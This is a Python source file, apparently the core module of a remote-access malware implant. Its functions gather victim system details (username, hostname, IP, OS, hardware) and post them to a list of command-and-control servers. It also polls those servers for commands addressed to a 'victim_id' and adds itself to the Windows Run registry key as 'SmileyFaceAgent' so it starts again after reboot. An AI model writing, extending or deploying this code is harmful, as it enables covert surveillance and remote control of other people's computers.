# core_utils.py
import os
import sys
import subprocess
import platform
import socket
import datetime
import getpass
import psutil
import json
import requests
import time

SYSTEM = platform.system().lower()

# Central command server (C2) used by payload modules
# Use a fallback mechanism to try multiple possible C2 addresses
C2_CANDIDATES = [
    os.environ.get("C2_URL"),
    "http://192.168.43.3:5000",
    "http://127.0.0.1:5000",
    "http://localhost:5000"
]
CENTRAL_SERVER = next((c for c in C2_CANDIDATES if c), "http://127.0.0.1:5000")

def get_base_url():
    return CENTRAL_SERVER.rstrip('/')

def run(cmd, shell=False, capture=True):
    try:
        result = subprocess.run(
            cmd, shell=shell, capture_output=capture, text=True,
            encoding='utf-8', errors='replace'
        )
        return result.stdout.strip()
    except:
        return ""

def get_system_info():
    return {
        "time": datetime.now().isoformat(),
        "user": getpass.getuser(),
        "hostname": socket.gethostname().lower(),
        "ip": socket.gethostbyname(socket.gethostname()),
        "os": platform.platform(),
        "cpu_count": psutil.cpu_count(),
        "ram_gb": round(psutil.virtual_memory().total / (1024**3), 1)
    }


def report_to_c2(data: dict, path: str = "/checkin"):
    """Send structured status updates to the central command server with retries."""
    payload = {**get_system_info(), **data}
    print(f"[Core] Attempting to report to C2 via path: {path}")
    
    # Try all candidate C2 servers
    for c2 in [c for c in C2_CANDIDATES if c]:
        try:
            url = f"{c2.rstrip('/')}{path}"
            print(f"[Core] Trying C2: {url}")
            resp = requests.post(url, json=payload, timeout=10)
            if resp.status_code == 200:
                print(f"[Core] Success: Reported to {url}")
                return True
            else:
                print(f"[Core] Failed: {url} returned status {resp.status_code}")
        except Exception as e:
            print(f"[Core] Error connecting to {url}: {e}")
            continue
    print("[Core] Error: All C2 candidates failed.")
    return False

def fetch_commands() -> dict:
    """Fetch pending commands from any available C2 server."""
    victim_id = socket.gethostname().lower()
    print(f"[Core] Fetching commands for victim: {victim_id}")
    for c2 in [c for c in C2_CANDIDATES if c]:
        try:
            url = f"{c2.rstrip('/')}/api/commands/{victim_id}"
            print(f"[Core] Checking C2 for commands: {url}")
            resp = requests.get(url, timeout=5)
            if resp.status_code == 200:
                data = resp.json()
                print(f"[Core] Success: Received from {url} -> {data}")
                return data
            else:
                print(f"[Core] Failed: {url} returned status {resp.status_code}")
        except Exception as e:
            print(f"[Core] Error fetching from {url}: {e}")
            continue
    return {"module": None, "action": None}

def ensure_persistence():
    """Adds the script to Windows Startup via Registry."""
    if SYSTEM != "windows":
        return False
    
    try:
        import winreg
        # Get the path of the current executable
        exe_path = os.path.realpath(sys.executable)
        if "python.exe" in exe_path.lower():
            # If running as script, use the script path instead
            exe_path = f'"{sys.executable}" "{os.path.realpath(sys.argv[0])}"'
        else:
            exe_path = f'"{exe_path}"'

        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "SmileyFaceAgent", 0, winreg.REG_SZ, exe_path)
        winreg.CloseKey(key)
        return True
    except Exception as e:
        print(f"[Core] Persistence failed: {e}")
        return False